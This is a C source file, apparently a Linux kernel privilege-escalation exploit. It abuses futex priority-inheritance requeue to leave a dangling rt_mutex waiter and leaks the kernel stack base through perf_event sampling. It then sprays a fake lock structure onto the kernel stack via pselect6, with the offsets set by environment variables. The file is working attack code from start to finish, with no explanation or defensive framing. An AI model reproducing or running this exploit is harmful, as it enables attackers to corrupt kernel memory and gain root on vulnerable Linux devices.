#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <time.h>
#include <unistd.h>
#include <fcntl.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/syscall.h>
#include <sys/select.h>
#include <sys/time.h>
#include <stdint.h>
#include <linux/perf_event.h>
#define FUTEX_LOCK_PI 6
#define FUTEX_CMP_REQUEUE_PI 12
#define FUTEX_WAIT_REQUEUE_PI 11
#define PF 128
static int *Bf,*L,*L2,*D; static int cfd=-1;
static volatile int w_owns_bf,h_owns_l,hb_enter,g_go;
static void lg(const char*s,long v){ char b[128]; int n=snprintf(b,sizeof b,"[pw25] %s=%ld\n",s,v);
    if(cfd>=0)write(cfd,b,n); fwrite(b,1,n,stderr); }
static int fut(int*u,int op,int val,void*to,int*u2,int v3){
    long r=syscall(SYS_futex,u,op|PF,val,to,u2,v3); return r<0?-errno:(int)r; }
static unsigned long envu(const char*n,unsigned long d){ const char*v=getenv(n);
    return (v&&v[0])?(unsigned long)strtoull(v,NULL,0):d; }

/* ---- 自采样：取本线程内核栈基 ---- */
static unsigned long leak_stack_base(void){
    struct perf_event_attr pe; memset(&pe,0,sizeof pe);
    pe.type=PERF_TYPE_SOFTWARE; pe.size=sizeof pe; pe.config=PERF_COUNT_SW_CPU_CLOCK;
    pe.sample_period=500; pe.sample_type=PERF_SAMPLE_IP|PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr=(1ULL<<31)|(1ULL<<32);
    pe.disabled=1; pe.exclude_kernel=0; pe.wakeup_events=1;
    int fd=(int)syscall(SYS_perf_event_open,&pe,0,-1,-1,0);
    if(fd<0){ lg("perf errno",errno); return 0; }
    size_t pg=4096,dsz=pg*64;
    struct perf_event_mmap_page *mp=mmap(NULL,dsz+pg,PROT_READ|PROT_WRITE,MAP_SHARED,fd,0);
    if(mp==MAP_FAILED){ close(fd); return 0; }
    ioctl(fd,PERF_EVENT_IOC_RESET,0); ioctl(fd,PERF_EVENT_IOC_ENABLE,0);
    for(int i=0;i<3000;i++){ syscall(SYS_getpid); }
    ioctl(fd,PERF_EVENT_IOC_DISABLE,0);
    unsigned long best=0; int bestc=0;
    unsigned long cand[32]; int cnt[32]; int nc=0;
    uint64_t head=mp->data_head, tail=mp->data_tail;
    unsigned char *data=(unsigned char*)mp+pg;
    while(tail<head){
        struct perf_event_header *h=(void*)(data+(tail&(dsz-1)));
        if(h->size<8||h->size>4096) break;
        if(h->type==PERF_RECORD_SAMPLE){
            unsigned char *p=(unsigned char*)h+sizeof(*h);
            uint64_t ip=*(uint64_t*)p; p+=8+8;         /* ip, abi */
            uint64_t sp=*(uint64_t*)p;                 /* sp (bit31) */
            if((ip>>40)==0xffffff && (sp>>40)==0xffffff){
                unsigned long b=sp & ~0x3fffUL; int k;
                for(k=0;k<nc;k++) if(cand[k]==b) break;
                if(k==nc){ if(nc<32){cand[nc]=b;cnt[nc]=0;nc++;} else continue; }
                if(++cnt[k]>bestc){bestc=cnt[k];best=b;}
            }
        }
        tail+=h->size;
    }
    mp->data_tail=tail;
    { char b[96]; int n=snprintf(b,sizeof b,"[pw25] stack base=%#lx votes=%d\n",best,bestc);
      if(cfd>=0)write(cfd,b,n); fwrite(b,1,n,stderr); }
    close(fd);
    return best;
}
static void stamp(unsigned long lockval){
    unsigned char fs[3*64]; struct timeval tv={0,0}; memset(fs,0,sizeof fs);
    *(unsigned long*)(fs+0x00)=envu("PW_WL",0);          /* waiter+0x10 = fake lock wait_lock */
    *(unsigned long*)(fs+0x08)=envu("PW_NODE",0);        /* waiter+0x18 = fake lock waiters.rb_node */
    *(unsigned long*)(fs+0x10)=envu("PW_LMOST",0);       /* waiter+0x20 = rb_leftmost */
    *(unsigned long*)(fs+0x20)=envu("PW_OWNER",0);       /* waiter+0x30 = fake lock owner */
    *(unsigned long*)(fs+0x40)=lockval;                  /* waiter+0x38 = waiter->lock */
    *(unsigned int *)(fs+0x48)=(unsigned)envu("PW_PRIO",0);
    errno=0; long r=syscall(SYS_pselect6,320,fs,fs+64,fs+128,&tv,(void*)0);
    lg("pselect(payload)",r<0?-errno:r);
}
static void *hb_thr(void*a){
    prctl(PR_SET_NAME,"PWHB",0,0,0);
    setpriority(PRIO_PROCESS,0,19);
    lg("HB lock_pi(L)",fut(L,FUTEX_LOCK_PI,0,NULL,NULL,0)); h_owns_l=1;
    while(!w_owns_bf) usleep(1000);
    hb_enter=1;
    lg("HB lock_pi(Bf)",fut(Bf,FUTEX_LOCK_PI,0,NULL,NULL,0));
    for(;;) sleep(1);
}
static void *w_thr(void*a){
    prctl(PR_SET_NAME,"PWW",0,0,0);
    lg("W lock_pi(Bf)",fut(Bf,FUTEX_LOCK_PI,0,NULL,NULL,0));
    lg("W lock_pi(D)",fut(D,FUTEX_LOCK_PI,0,NULL,NULL,0)); w_owns_bf=1;
    while(!(h_owns_l&&hb_enter)) usleep(1000);
    lg("W WAIT_REQUEUE_PI",fut(L2,FUTEX_WAIT_REQUEUE_PI,0,NULL,L,0));
    for(;;) sleep(1);
}
int main(void){
    mkdir("/dev",0755); cfd=open("/dev/console",O_WRONLY); prctl(PR_SET_NAME,"PWM",0,0,0);
    char*m=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
    Bf=(int*)m; L=(int*)(m+64); L2=(int*)(m+128); D=(int*)(m+192); *Bf=*L=*L2=*D=0;
    { unsigned long base=leak_stack_base();          /* ★先拿到本线程内核栈基 */
      if(!base){ lg("no stack leak",0); }
      pthread_t w,hb; pthread_create(&w,NULL,w_thr,NULL); pthread_create(&hb,NULL,hb_thr,NULL);
      while(!(w_owns_bf&&h_owns_l&&hb_enter)) usleep(1000);
      usleep(300000);
      { int r=fut(L2,FUTEX_CMP_REQUEUE_PI,1,(void*)1,L,0); lg("M REQ(rollback)",r); }
      usleep(150000);
      { unsigned long waiter=base+0x3c38UL;          /* 设备几何：waiter = 栈基+0x3c38 */
        unsigned long fakelock=waiter+0x10UL;        /* 自引用假 lock（落在 pselect 覆盖区） */
        char b[160]; int n=snprintf(b,sizeof b,"[pw25] waiter=%#lx fakelock=%#lx\n",waiter,fakelock);
        if(cfd>=0)write(cfd,b,n); fwrite(b,1,n,stderr);
        stamp(fakelock); }
      __sync_synchronize(); g_go=1;
    }
    for(;;) sleep(1);
}
